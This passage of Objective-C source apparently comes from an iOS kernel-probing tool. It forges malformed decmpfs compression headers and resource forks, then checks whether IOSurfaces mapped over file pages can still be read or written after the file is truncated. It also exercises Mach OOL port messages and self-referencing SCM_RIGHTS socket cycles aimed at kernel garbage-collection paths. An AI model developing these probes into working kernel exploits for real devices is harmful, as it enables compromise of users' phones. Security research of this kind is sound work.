                                                uint32_t dataRecLen = (uint32_t)(12 + chunkLen);
                                                uint32_t dataTotalLen = 4U + dataRecLen;
                                                size_t mapOff = 256 + dataTotalLen;
                                                size_t rsrcSz = mapOff + 50;
                                                uint8_t *rsrc = (uint8_t *)calloc(1, rsrcSz);
                                                if (rsrc) {
                                                    uint32_t dataOffBE = htonl(256);
                                                    uint32_t mapOffBE = htonl((uint32_t)mapOff);
                                                    uint32_t dataLenBE = htonl(dataTotalLen);
                                                    uint32_t mapLenBE = htonl(50);
                                                    memcpy(rsrc + 0, &dataOffBE, 4);
                                                    memcpy(rsrc + 4, &mapOffBE, 4);
                                                    memcpy(rsrc + 8, &dataLenBE, 4);
                                                    memcpy(rsrc + 12, &mapLenBE, 4);
                                                    uint32_t recLenBE = htonl(dataRecLen);
                                                    memcpy(rsrc + 256, &recLenBE, 4);
                                                    uint32_t nBlkLE = 1, offLE = (t4Mode == 5) ? 0U : 0x0cU, lenLE = chunkLen;
                                                    memcpy(rsrc + 260, &nBlkLE, 4);
                                                    memcpy(rsrc + 264, &offLE, 4);
                                                    memcpy(rsrc + 268, &lenLE, 4);
                                                    if (t4Mode == 3) {
                                                        rsrc[272] = 0xff;
                                                        memcpy(rsrc + 273, rawBlk, sizeof(rawBlk));
                                                    } else {
                                                        memcpy(rsrc + 272, chunkSrc, chunkLen);
                                                    }
                                                    uint8_t *rmap = rsrc + mapOff;
                                                    memcpy(rmap, rsrc, 16);
                                                    uint16_t typeOffBE = htons(28);
                                                    uint16_t nameOffBE = htons(50);
                                                    uint16_t zero16 = 0;
                                                    uint16_t refOffBE = htons(10);
                                                    uint16_t resIdBE = htons((t4Mode == 4) ? 0 : 1);
                                                    uint16_t noNameBE = htons(0xffff);
                                                    memcpy(rmap + 24, &typeOffBE, 2);
                                                    memcpy(rmap + 26, &nameOffBE, 2);
                                                    memcpy(rmap + 28, &zero16, 2);
                                                    memcpy(rmap + 30, "cmpf", 4);
                                                    memcpy(rmap + 34, &zero16, 2);
                                                    memcpy(rmap + 36, &refOffBE, 2);
                                                    memcpy(rmap + 38, &resIdBE, 2);
                                                    memcpy(rmap + 40, &noNameBE, 2);
                                                    int rXa = -1, rRf = -1, rCf = -1;
                                                    if (t4Mode == 7) {
                                                        rRf = fsetxattr(v4Fd, "com.apple.ResourceFork", rsrc, rsrcSz, 0, 0);
                                                        rXa = fsetxattr(v4Fd, "com.apple.decmpfs", hdr4, sizeof(hdr4), 0, 0);
                                                        rCf = fchflags(v4Fd, 0x00000020U);
                                                    } else {
                                                        rXa = fsetxattr(v4Fd, "com.apple.decmpfs", hdr4, sizeof(hdr4), 0, 0);
                                                        rRf = fsetxattr(v4Fd, "com.apple.ResourceFork", rsrc, rsrcSz, 0, 0);
                                                        rCf = chflags(dc3Path.fileSystemRepresentation, 0x00000020U);
                                                    }
                                                    if (t4Mode == 0) {
                                                        dc4Xa = rXa; dc4Rf = rRf; dc4Cf = rCf;
                                                        uint8_t gDec[16] = {0};
                                                        dc4GetXa = fgetxattr(v4Fd, "com.apple.decmpfs", gDec, sizeof(gDec), 0, XATTR_SHOWCOMPRESSION);
                                                        if (dc4GetXa == 16) { memcpy(&dc4ReadMagic, gDec, 4); memcpy(&dc4ReadType, gDec + 4, 4); }
                                                        dc4GetRf = fgetxattr(v4Fd, "com.apple.ResourceFork", NULL, 0, 0, XATTR_SHOWCOMPRESSION);
                                                        struct stat st4 = {0};
                                                        if (fstat(v4Fd, &st4) == 0) dc4Flags = st4.st_flags;
                                                    }
                                                    if (rXa == 0 && rRf == 0) {
                                                        errno = 0;
                                                        int vr4 = open(dc3Path.fileSystemRepresentation, O_RDONLY);
                                                        int vr4OpErr = (vr4 >= 0) ? 0 : errno;
                                                        if (vr4 >= 0) {
                                                            errno = 0;
                                                            if (t4Mode == 0) {
                                                                dc4vRd = pread(vr4, &dc4vB0, 1, 0);
                                                                dc4vErr = (dc4vRd >= 0) ? 0 : errno;
                                                                void *v4m = mmap(NULL, sizeof(rawBlk), PROT_READ, MAP_PRIVATE, vr4, 0);
                                                                if (v4m != MAP_FAILED) {
                                                                    dc4MapOk = 1;
                                                                    dc4MapB0 = ((const uint8_t *)v4m)[0];
                                                                    munmap(v4m, sizeof(rawBlk));
                                                                }
                                                            } else if (t4Mode == 1) {
                                                                dc4misRd = pread(vr4, &dc4misB0, 1, 0);
                                                                dc4misErr = (dc4misRd >= 0) ? 0 : errno;
                                                            } else if (t4Mode == 2) {
                                                                dc4hugeRd = pread(vr4, &dc4hugeB0, 1, 0);
                                                                dc4hugeErr = (dc4hugeRd >= 0) ? 0 : errno;
                                                            } else if (t4Mode == 3) {
                                                                dc4rawRd = pread(vr4, &dc4rawB0, 1, 0);
                                                                dc4rawErr = (dc4rawRd >= 0) ? 0 : errno;
                                                            } else if (t4Mode == 4) {
                                                                dc4id0Rd = pread(vr4, &dc4id0B0, 1, 0);
                                                                dc4id0Err = (dc4id0Rd >= 0) ? 0 : errno;
                                                            } else if (t4Mode == 5) {
                                                                dc4off0Rd = pread(vr4, &dc4off0B0, 1, 0);
                                                                dc4off0Err = (dc4off0Rd >= 0) ? 0 : errno;
                                                            } else if (t4Mode == 6) {
                                                                dc4_64kRd = pread(vr4, &dc4_64kB0, 1, 0);
                                                                dc4_64kErr = (dc4_64kRd >= 0) ? 0 : errno;
                                                            } else {
                                                                dc4_fchRd = pread(vr4, &dc4_fchB0, 1, 0);
                                                                dc4_fchErr = (dc4_fchRd >= 0) ? 0 : errno;
                                                            }
                                                            close(vr4);
                                                        } else {
                                                            if (t4Mode == 0) { dc4_opErr = vr4OpErr; dc4vErr = vr4OpErr; }
                                                            else if (t4Mode == 1) dc4misErr = vr4OpErr;
                                                            else if (t4Mode == 2) dc4hugeErr = vr4OpErr;
                                                            else if (t4Mode == 3) dc4rawErr = vr4OpErr;
                                                            else if (t4Mode == 4) dc4id0Err = vr4OpErr;
                                                            else if (t4Mode == 5) dc4off0Err = vr4OpErr;
                                                            else if (t4Mode == 6) dc4_64kErr = vr4OpErr;
                                                            else dc4_fchErr = vr4OpErr;
                                                        }
                                                        chflags(dc3Path.fileSystemRepresentation, 0);
                                                    }
                                                    free(rsrc);
                                                }
                                                close(v4Fd);
                                                unlink(dc3Path.fileSystemRepresentation);
                                            }
                                        }
                                        if (raw64k) free(raw64k);
                                        if (cmp64Buf) free(cmp64Buf);
                                    }
                                    free(cmpBuf);
                                }
                            }

                            NSString *fpPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_fsfp_%d.bin", getpid()]];
                            int fpW = open(fpPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                            int fpTrRc = -1, fpAdvRc = -1, fpAdvErr = 0, fpMsRc = -1, fpMsErr = 0;
                            kern_return_t fpRemKr = KERN_INVALID_ARGUMENT, fpRd1 = KERN_INVALID_ARGUMENT, fpRd2 = KERN_INVALID_ARGUMENT, fpWr1 = KERN_INVALID_ARGUMENT;
                            uint8_t fpB1 = 0, fpB2 = 0;
                            int fpSurf1 = 0, fpSurf2 = 0, fpSurfW = 0;
                            int fpMadv = -1, fpMadvErr = 0;
                            kern_return_t fpSwLk = KERN_INVALID_ARGUMENT, fpSwRd = KERN_INVALID_ARGUMENT, fpSwWr = KERN_INVALID_ARGUMENT;
                            kern_return_t fpSwMapKr = KERN_INVALID_ARGUMENT, fpSwMapRd = KERN_INVALID_ARGUMENT;
                            uint8_t fpSwB0 = 0, fpSwMapB0 = 0;
                            mach_port_t fpSwPort = MACH_PORT_NULL;
                            size_t fpSwSz = 0;
                            kern_return_t fpSwRegKr = KERN_INVALID_ARGUMENT, fpMwRegKr = KERN_INVALID_ARGUMENT, fpPostMwRegKr = KERN_INVALID_ARGUMENT;
                            vm_size_t fpSwRegSz = 0, fpMwRegSz = 0, fpPostMwRegSz = 0; vm_prot_t fpSwCur = 0, fpSwMax = 0;
                            int fpSwSame = 0, fpMwSame = 0, fpPostMwSame = 0; long long fpSwGap = -1, fpMwGap = -1; int fpSwNull = 0, fpSameVa = 0;
                            uint32_t fpSwId = 0;
                            kern_return_t fpMwRd = KERN_INVALID_ARGUMENT; uint8_t fpMwB0 = 0;
                            if (fpW >= 0) {
                                fcntl(fpW, F_NOCACHE, 1);
                                uint8_t *fpBuf = (uint8_t *)malloc(ps * 2);
                                if (fpBuf) {
                                    memset(fpBuf, 0x51, ps);
                                    memset(fpBuf + ps, 0x52, ps);
                                    write(fpW, fpBuf, ps * 2);
                                    fsync(fpW);
                                    free(fpBuf);
                                }
                                close(fpW);
                                int fpR = open(fpPath.fileSystemRepresentation, O_RDONLY);
                                int fpRW = open(fpPath.fileSystemRepresentation, O_RDWR);
                                if (fpR >= 0 && fpRW >= 0) {
                                    fcntl(fpR, F_NOCACHE, 1);
                                    void *fpMap = mmap(NULL, ps * 4, PROT_READ, MAP_PRIVATE, fpR, 0);
                                    if (fpMap != MAP_FAILED) {
                                        vm_address_t fpRem = 0; vm_prot_t fpC = 0, fpM = 0;
                                        fpRemKr = vm_remap(mach_task_self(), &fpRem, ps * 4, 0, VM_FLAGS_ANYWHERE,
                                                           mach_task_self(), (vm_address_t)fpMap, TRUE, &fpC, &fpM, VM_INHERIT_COPY);
                                        fpTrRc = ftruncate(fpRW, (off_t)ps);
                                        struct radvisory rad = { (off_t)ps, (int)(ps * 2) };
                                        errno = 0;
                                        fpAdvRc = fcntl(fpR, F_RDADVISE, &rad);
                                        fpAdvErr = (fpAdvRc == 0) ? 0 : errno;
                                        if (fpRemKr == KERN_SUCCESS && fpRem) {
                                            errno = 0;
                                            fpMsRc = msync((void *)(fpRem + ps), ps * 2, MS_SYNC);
                                            fpMsErr = (fpMsRc == 0) ? 0 : errno;
                                            vm_size_t gfp = 0;
                                            fpRd1 = vm_read_overwrite(mach_task_self(), fpRem + ps, 1, (vm_address_t)&fpB1, &gfp);
                                            fpRd2 = vm_read_overwrite(mach_task_self(), fpRem + ps * 2, 1, (vm_address_t)&fpB2, &gfp);
                                            IOSurfaceRef s1 = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                                                @"IOSurfaceAddress": @((uint64_t)(fpRem + ps)),
                                                (__bridge NSString *)kIOSurfaceAllocSize: @(ps)
                                            });
                                            if (s1) { fpSurf1 = 1; CFRelease(s1); }
                                            IOSurfaceRef s2 = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                                                @"IOSurfaceAddress": @((uint64_t)(fpRem + ps * 2)),
                                                (__bridge NSString *)kIOSurfaceAllocSize: @(ps)
                                            });
                                            if (s2) { fpSurf2 = 1; CFRelease(s2); }
                                            if (vm_protect(mach_task_self(), fpRem + ps, ps, FALSE, VM_PROT_READ | VM_PROT_WRITE) == KERN_SUCCESS) {
                                                uint8_t wb = 0x7a;
                                                fpWr1 = vm_write(mach_task_self(), fpRem + ps, (vm_offset_t)&wb, 1);
                                            }
                                            vm_deallocate(mach_task_self(), fpRem, ps * 4);
                                        }
                                        void *fpMapW = mmap(NULL, ps * 2, PROT_READ | PROT_WRITE, MAP_PRIVATE, fpR, 0);
                                        if (fpMapW != MAP_FAILED) {
                                            vm_address_t mwOrig = (vm_address_t)((uintptr_t)fpMapW + ps);
                                            vm_address_t mwA = mwOrig;
                                            vm_region_basic_info_data_64_t mwI; mach_msg_type_number_t mwC = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t mwO = MACH_PORT_NULL;
                                            fpMwRegKr = vm_region_64(mach_task_self(), &mwA, &fpMwRegSz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&mwI, &mwC, &mwO);
                                            if (fpMwRegKr == KERN_SUCCESS) { fpMwSame = (mwA == mwOrig) ? 1 : 0; fpMwGap = (long long)((int64_t)mwA - (int64_t)mwOrig); }
                                            vm_size_t gmw = 0;
                                            fpMwRd = vm_read_overwrite(mach_task_self(), mwOrig, 1, (vm_address_t)&fpMwB0, &gmw);
                                            errno = 0;
                                            fpMadv = madvise((void *)mwOrig, ps, MADV_WILLNEED);
                                            fpMadvErr = (fpMadv == 0) ? 0 : errno;
                                            IOSurfaceRef sw = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                                                @"IOSurfaceAddress": @((uint64_t)mwOrig),
                                                (__bridge NSString *)kIOSurfaceAllocSize: @(ps)
                                            });
                                            if (sw) {
                                                fpSurfW = 1;
                                                fpSwId = IOSurfaceGetID(sw);
                                                fpSwSz = IOSurfaceGetAllocSize(sw);
                                                vm_address_t pmwA = mwOrig;
                                                vm_region_basic_info_data_64_t pmwI; mach_msg_type_number_t pmwC = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t pmwO = MACH_PORT_NULL;
                                                fpPostMwRegKr = vm_region_64(mach_task_self(), &pmwA, &fpPostMwRegSz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&pmwI, &pmwC, &pmwO);
                                                if (fpPostMwRegKr == KERN_SUCCESS) {
                                                    fpPostMwSame = (pmwA == mwOrig) ? 1 : 0;
                                                    if (pmwO != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), pmwO);
                                                }
                                                fpSwLk = IOSurfaceLock(sw, 0, NULL);
                                                if (fpSwLk == KERN_SUCCESS) {
                                                    void *swBase = IOSurfaceGetBaseAddress(sw);
                                                    if (swBase) {
                                                        fpSameVa = ((uintptr_t)swBase == (uintptr_t)mwOrig) ? 1 : 0;
                                                        vm_address_t rA = (vm_address_t)swBase;
                                                        vm_region_basic_info_data_64_t rI; mach_msg_type_number_t rC = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t rO = MACH_PORT_NULL;
                                                        fpSwRegKr = vm_region_64(mach_task_self(), &rA, &fpSwRegSz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&rI, &rC, &rO);
                                                        if (fpSwRegKr == KERN_SUCCESS) { fpSwCur = rI.protection; fpSwMax = rI.max_protection; fpSwSame = (rA == (vm_address_t)swBase) ? 1 : 0; fpSwGap = (long long)((int64_t)rA - (int64_t)(vm_address_t)swBase); }
                                                        vm_size_t gsw = 0;
                                                        fpSwRd = vm_read_overwrite(mach_task_self(), (vm_address_t)swBase, 1, (vm_address_t)&fpSwB0, &gsw);
                                                        uint8_t wsw = 0x7b;
                                                        fpSwWr = vm_write(mach_task_self(), (vm_address_t)swBase, (vm_offset_t)&wsw, 1);
                                                    } else { fpSwNull = 1; }
                                                    IOSurfaceUnlock(sw, 0, NULL);
                                                }
                                                fpSwPort = IOSurfaceCreateMachPort(sw);
                                                if (fpSwPort != MACH_PORT_NULL) {
                                                    IOSurfaceRef swFromPort = IOSurfaceLookupFromMachPort(fpSwPort);
                                                    if (swFromPort) {
                                                        vm_address_t mpAddr = 0;
                                                        vm_prot_t mpCur = 0, mpMax = 0;
                                                        if (IOSurfaceLock(swFromPort, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                                                            void *pBase = IOSurfaceGetBaseAddress(swFromPort);
                                                            if (pBase) {
                                                                fpSwMapKr = vm_remap(mach_task_self(), &mpAddr, ps, 0, VM_FLAGS_ANYWHERE,
                                                                                     mach_task_self(), (vm_address_t)pBase, FALSE, &mpCur, &mpMax, VM_INHERIT_NONE);
                                                                if (fpSwMapKr == KERN_SUCCESS && mpAddr) {
                                                                    vm_size_t gmp = 0;
                                                                    fpSwMapRd = vm_read_overwrite(mach_task_self(), mpAddr, 1, (vm_address_t)&fpSwMapB0, &gmp);
                                                                    vm_deallocate(mach_task_self(), mpAddr, ps);
                                                                }
                                                            }
                                                            IOSurfaceUnlock(swFromPort, kIOSurfaceLockReadOnly, NULL);
                                                        }
                                                        CFRelease(swFromPort);
                                                    }
                                                    mach_port_deallocate(mach_task_self(), fpSwPort);
                                                }
                                                CFRelease(sw);
                                            }
                                            munmap(fpMapW, ps * 2);
                                        }
                                        munmap(fpMap, ps * 4);
                                    }
                                }
                                if (fpR >= 0) close(fpR);
                                if (fpRW >= 0) close(fpRW);
                                unlink(fpPath.fileSystemRepresentation);
                            }
                            int fpPreSw = 0, fpPreTr = -1;
                            uint32_t fpPreSwId = 0;
                            kern_return_t fpPreLk = KERN_INVALID_ARGUMENT, fpPreRd = KERN_INVALID_ARGUMENT, fpPreWr = KERN_INVALID_ARGUMENT, fpPreMpRm = KERN_INVALID_ARGUMENT, fpPreMpRd = KERN_INVALID_ARGUMENT, fpPrePostRd = KERN_INVALID_ARGUMENT;
                            uint8_t fpPreB0 = 0, fpPreMpB0 = 0, fpPrePostB0 = 0;
                            NSString *fpPath2 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_fsfp_pre_%d.bin", getpid()]];
                            int fpW2 = open(fpPath2.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                            if (fpW2 >= 0) {
                                uint8_t *fpBuf2 = (uint8_t *)malloc(ps * 2);
                                if (fpBuf2) {
                                    memset(fpBuf2, 0x61, ps);
                                    memset(fpBuf2 + ps, 0x62, ps);
                                    write(fpW2, fpBuf2, ps * 2);
                                    fsync(fpW2);
                                    free(fpBuf2);
                                }
                                close(fpW2);
                                int fpR2 = open(fpPath2.fileSystemRepresentation, O_RDONLY);
                                int fpRW2 = open(fpPath2.fileSystemRepresentation, O_RDWR);
                                if (fpR2 >= 0 && fpRW2 >= 0) {
                                    void *fpMapPre = mmap(NULL, ps * 2, PROT_READ | PROT_WRITE, MAP_PRIVATE, fpR2, 0);
                                    if (fpMapPre != MAP_FAILED) {
                                        vm_address_t prePage2 = (vm_address_t)((uintptr_t)fpMapPre + ps);
                                        volatile uint8_t faultByte = *(volatile uint8_t *)prePage2;
                                        (void)faultByte;
                                        IOSurfaceRef preSw = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                                            @"IOSurfaceAddress": @((uint64_t)prePage2),
                                            (__bridge NSString *)kIOSurfaceAllocSize: @(ps)
                                        });
                                        if (preSw) {
                                            fpPreSw = 1;
                                            fpPreSwId = IOSurfaceGetID(preSw);
                                            fpPreTr = ftruncate(fpRW2, (off_t)ps);
                                            fpPreLk = IOSurfaceLock(preSw, 0, NULL);
                                            if (fpPreLk == KERN_SUCCESS) {
                                                void *preBase = IOSurfaceGetBaseAddress(preSw);
                                                if (preBase) {
                                                    vm_size_t gpre = 0;
                                                    fpPreRd = vm_read_overwrite(mach_task_self(), (vm_address_t)preBase, 1, (vm_address_t)&fpPreB0, &gpre);
                                                    uint8_t wb = 0x77;
                                                    fpPreWr = vm_write(mach_task_self(), (vm_address_t)preBase, (vm_offset_t)&wb, 1);
                                                }
                                                IOSurfaceUnlock(preSw, 0, NULL);
                                            }
                                            mach_port_t prePort = IOSurfaceCreateMachPort(preSw);
                                            munmap(fpMapPre, ps * 2);
                                            fpMapPre = MAP_FAILED;
                                            close(fpR2); fpR2 = -1;
                                            close(fpRW2); fpRW2 = -1;
                                            if (IOSurfaceLock(preSw, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                                                void *postBase = IOSurfaceGetBaseAddress(preSw);
                                                if (postBase) {
                                                    vm_size_t gpost = 0;
                                                    fpPrePostRd = vm_read_overwrite(mach_task_self(), (vm_address_t)postBase, 1, (vm_address_t)&fpPrePostB0, &gpost);
                                                }
                                                IOSurfaceUnlock(preSw, kIOSurfaceLockReadOnly, NULL);
                                            }
                                            if (prePort != MACH_PORT_NULL) {
                                                IOSurfaceRef preFromPort = IOSurfaceLookupFromMachPort(prePort);
                                                if (preFromPort) {
                                                    if (IOSurfaceLock(preFromPort, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                                                        void *ppBase = IOSurfaceGetBaseAddress(preFromPort);
                                                        if (ppBase) {
                                                            vm_address_t pmAddr = 0; vm_prot_t pmC = 0, pmM = 0;
                                                            fpPreMpRm = vm_remap(mach_task_self(), &pmAddr, ps, 0, VM_FLAGS_ANYWHERE,
                                                                                 mach_task_self(), (vm_address_t)ppBase, FALSE, &pmC, &pmM, VM_INHERIT_NONE);
                                                            if (fpPreMpRm == KERN_SUCCESS && pmAddr) {
                                                                vm_size_t gpm = 0;
                                                                fpPreMpRd = vm_read_overwrite(mach_task_self(), pmAddr, 1, (vm_address_t)&fpPreMpB0, &gpm);
                                                                vm_deallocate(mach_task_self(), pmAddr, ps);
                                                            }
                                                        }
                                                        IOSurfaceUnlock(preFromPort, kIOSurfaceLockReadOnly, NULL);
                                                    }
                                                    CFRelease(preFromPort);
                                                }
                                                mach_port_deallocate(mach_task_self(), prePort);
                                            }
                                            CFRelease(preSw);
                                        }
                                        if (fpMapPre != MAP_FAILED) munmap(fpMapPre, ps * 2);
                                    }
                                }
                                if (fpR2 >= 0) close(fpR2);
                                if (fpRW2 >= 0) close(fpRW2);
                                unlink(fpPath2.fileSystemRepresentation);
                            }

                            [report appendFormat:@"  decmpfsZlib(27.2): xattr=%d(%d) chflags=%d(%d) rd=%zd(%d,0x%02x) t3z=%zd(%d,0x%02x) t3r=%zd(%d,0x%02x) t3v=%zd(%d,0x%02x) t3short=(rd=%zd,e=%d,b0=0x%02x,b16=0x%02x,nz=%d,aa=%d) t4=(%d,%d,%d,g=%zd/%zd,f=0x%x,m=0x%x/t=%u,op=%d) t4v=%zd(%d,0x%02x,m=%d:0x%02x) t4raw=%zd(%d,0x%02x) t4id0=%zd(%d,0x%02x) t4off0=%zd(%d,0x%02x) t4_64k=%zd(%d,0x%02x) t4_fch=%zd(%d,0x%02x) t4mis=%zd(%d,0x%02x) t4huge=%zd(%d,0x%02x) | fileSnapFaultPage(27.3): rem=0x%x tr=%d radv=%d(%d) ms=%d(%d) p1=(0x%x:0x%02x,s=%d,w=0x%x) p2=(0x%x:0x%02x,s=%d,mw=0x%x:0x%02x,mwReg=0x%x:0x%zx:same=%d:gap=%lld,postMw=0x%x:0x%zx:same=%d,sw=%d:id=%u,va=%d,sz=%zu,reg=0x%x:0x%zx:%x/%x:same=%d:gap=%lld:nul=%d,ma=%d/%d,lk=0x%x,rd=0x%x:0x%02x,wr=0x%x,mp=%d:rm=0x%x:rd=0x%x:0x%02x) preSw=(sw=%d:id=%u,tr=%d,lk=0x%x,rd=0x%x:0x%02x,wr=0x%x,post=0x%x:0x%02x,rm=0x%x:rd=0x%x:0x%02x)\n",
                             dcXaRc, dcXaErr, dcChfRc, dcChfErr, dcRd, dcRdErr, dcB0,
                             dc3zRd, dc3zErr, dc3zB0, dc3rRd, dc3rErr, dc3rB0,
                             dc3vRd, dc3vErr, dc3vB0,
                             dc3shortRd, dc3shortErr, dc3shortB0, dc3shortB16, dc3shortNzTail, dc3shortAaTail,
                             dc4Xa, dc4Rf, dc4Cf, dc4GetXa, dc4GetRf, dc4Flags, dc4ReadMagic, dc4ReadType, dc4_opErr,
                             dc4vRd, dc4vErr, dc4vB0, dc4MapOk, dc4MapB0,
                             dc4rawRd, dc4rawErr, dc4rawB0, dc4id0Rd, dc4id0Err, dc4id0B0, dc4off0Rd, dc4off0Err, dc4off0B0,
                             dc4_64kRd, dc4_64kErr, dc4_64kB0, dc4_fchRd, dc4_fchErr, dc4_fchB0,
                             dc4misRd, dc4misErr, dc4misB0, dc4hugeRd, dc4hugeErr, dc4hugeB0,
                             fpRemKr, fpTrRc, fpAdvRc, fpAdvErr, fpMsRc, fpMsErr,
                             fpRd1, fpB1, fpSurf1, fpWr1, fpRd2, fpB2, fpSurf2, fpMwRd, fpMwB0,
                             fpMwRegKr, (size_t)fpMwRegSz, fpMwSame, fpMwGap,
                             fpPostMwRegKr, (size_t)fpPostMwRegSz, fpPostMwSame,
                             fpSurfW, fpSwId, fpSameVa, fpSwSz,
                             fpSwRegKr, (size_t)fpSwRegSz, (unsigned)fpSwCur, (unsigned)fpSwMax, fpSwSame, fpSwGap, fpSwNull,
                             fpMadv, fpMadvErr, fpSwLk, fpSwRd, fpSwB0, fpSwWr,
                             fpSwPort != MACH_PORT_NULL, fpSwMapKr, fpSwMapRd, fpSwMapB0,
                             fpPreSw, fpPreSwId, fpPreTr, fpPreLk, fpPreRd, fpPreB0, fpPreWr, fpPrePostRd, fpPrePostB0, fpPreMpRm, fpPreMpRd, fpPreMpB0];
                        }
                    }
                }

                if (seAddr) vm_deallocate(mach_task_self(), seAddr, ps * 2);
                if (snapEntry != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), snapEntry);
                if (remapCopy) vm_deallocate(mach_task_self(), remapCopy, ps * 2);
                if (shMap != MAP_FAILED) munmap(shMap, ps * 2);
                if (privMap != MAP_FAILED) munmap(privMap, ps * 2);
            }
            if (buf0) free(buf0);
            if (buf1) free(buf1);
            close(sfd);
            unlink(snapPath.fileSystemRepresentation);
        }
    }

    [KPLog.shared setBreadcrumb:@"kernel:phase3_ool"];
    [report appendString:@"\n--- Phase 3: Benign Mach OOL Ports Boundary Check ---\n"];
    mach_port_t qport = MACH_PORT_NULL;
    kern_return_t palloc = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &qport);
    if (palloc == KERN_SUCCESS) {
        mach_port_insert_right(mach_task_self(), qport, qport, MACH_MSG_TYPE_MAKE_SEND);
        typedef struct {
            mach_msg_header_t hdr;
            mach_msg_body_t body;
            mach_msg_ool_ports_descriptor_t ool;
        } KPOOLMsg;
        mach_port_t nullPorts[4] = { MACH_PORT_NULL, MACH_PORT_NULL, MACH_PORT_NULL, MACH_PORT_NULL };
        KPOOLMsg msg;
        memset(&msg, 0, sizeof(msg));
        msg.hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
        msg.hdr.msgh_size = sizeof(msg);
        msg.hdr.msgh_remote_port = qport;
        msg.hdr.msgh_id = 0x5635;
        msg.body.msgh_descriptor_count = 1;
        msg.ool.address = nullPorts;
        msg.ool.count = 4;
        msg.ool.deallocate = FALSE;
        msg.ool.copy = MACH_MSG_PHYSICAL_COPY;
        msg.ool.disposition = MACH_MSG_TYPE_COPY_SEND;
        msg.ool.type = MACH_MSG_OOL_PORTS_DESCRIPTOR;
        kern_return_t skr = mach_msg(&msg.hdr, MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                                     sizeof(msg), 0, MACH_PORT_NULL, 100, MACH_PORT_NULL);
        [report appendFormat:@"  ool_ports_send(4xNULL) -> kr=0x%x\n", skr];
        mach_port_destroy(mach_task_self(), qport);
    } else {
        [report appendFormat:@"  mach_port_allocate failed: 0x%x\n", palloc];
    }

    [KPLog.shared setBreadcrumb:@"kernel:phase3b_uipc"];
    [report appendString:@"\n--- Phase 3B: AF_UNIX SCM_RIGHTS & unp_gc / fg_removeuipc Boundary ---\n"];
    {
        int sv[2] = { -1, -1 };
        int spRc = socketpair(AF_UNIX, SOCK_STREAM, 0, sv);
        int spErr = (spRc == 0) ? 0 : errno;
        ssize_t sent1 = -1, recv1 = -1, sentCyc = -1;
        int rxFd = -1, peekFlags = 0;
        if (spRc == 0) {
            int pfd[2] = { -1, -1 };
            pipe(pfd);
            uint8_t cbuf[CMSG_SPACE(sizeof(int) * 2)];
            memset(cbuf, 0, sizeof(cbuf));
            char data1 = 'K';
            struct iovec iov1 = { .iov_base = &data1, .iov_len = 1 };
            struct msghdr msg1;
            memset(&msg1, 0, sizeof(msg1));
            msg1.msg_iov = &iov1;
            msg1.msg_iovlen = 1;
            msg1.msg_control = cbuf;
            msg1.msg_controllen = CMSG_SPACE(sizeof(int));
            struct cmsghdr *cm1 = CMSG_FIRSTHDR(&msg1);
            cm1->cmsg_level = SOL_SOCKET;
            cm1->cmsg_type = SCM_RIGHTS;
            cm1->cmsg_len = CMSG_LEN(sizeof(int));
            int sendFd = (pfd[0] >= 0) ? pfd[0] : sv[0];
            memcpy(CMSG_DATA(cm1), &sendFd, sizeof(int));
            sent1 = sendmsg(sv[0], &msg1, 0);
            if (pfd[0] >= 0) close(pfd[0]);
            if (pfd[1] >= 0) close(pfd[1]);

            uint8_t rcbuf[CMSG_SPACE(sizeof(int) * 4)];
            memset(rcbuf, 0, sizeof(rcbuf));
            char rdata = 0;
            struct iovec riov = { .iov_base = &rdata, .iov_len = 1 };
            struct msghdr rmsg;
            memset(&rmsg, 0, sizeof(rmsg));
            rmsg.msg_iov = &riov;
            rmsg.msg_iovlen = 1;
            rmsg.msg_control = rcbuf;
            rmsg.msg_controllen = sizeof(rcbuf);
            recv1 = recvmsg(sv[1], &rmsg, 0);
            peekFlags = rmsg.msg_flags;
            struct cmsghdr *rcm = CMSG_FIRSTHDR(&rmsg);
            if (rcm && rcm->cmsg_level == SOL_SOCKET && rcm->cmsg_type == SCM_RIGHTS &&
                rcm->cmsg_len >= CMSG_LEN(sizeof(int))) {
                memcpy(&rxFd, CMSG_DATA(rcm), sizeof(int));
                if (rxFd >= 0) close(rxFd);
            }
            close(sv[0]);
            close(sv[1]);
        }
        // Closed self-referential socketpair cycle to exercise unp_gc / fg_removeuipc
        int cyc[2] = { -1, -1 };
        int cycRc = socketpair(AF_UNIX, SOCK_STREAM, 0, cyc);
        if (cycRc == 0) {
            uint8_t cbuf2[CMSG_SPACE(sizeof(int) * 2)];
            memset(cbuf2, 0, sizeof(cbuf2));
            char data2 = 'G';
            struct iovec iov2 = { .iov_base = &data2, .iov_len = 1 };
            struct msghdr msg2;
            memset(&msg2, 0, sizeof(msg2));
            msg2.msg_iov = &iov2;
            msg2.msg_iovlen = 1;
            msg2.msg_control = cbuf2;
            msg2.msg_controllen = CMSG_SPACE(sizeof(int) * 2);
            struct cmsghdr *cm2 = CMSG_FIRSTHDR(&msg2);
            cm2->cmsg_level = SOL_SOCKET;
            cm2->cmsg_type = SCM_RIGHTS;
            cm2->cmsg_len = CMSG_LEN(sizeof(int) * 2);
            memcpy(CMSG_DATA(cm2), cyc, sizeof(int) * 2);
            sentCyc = sendmsg(cyc[0], &msg2, 0);
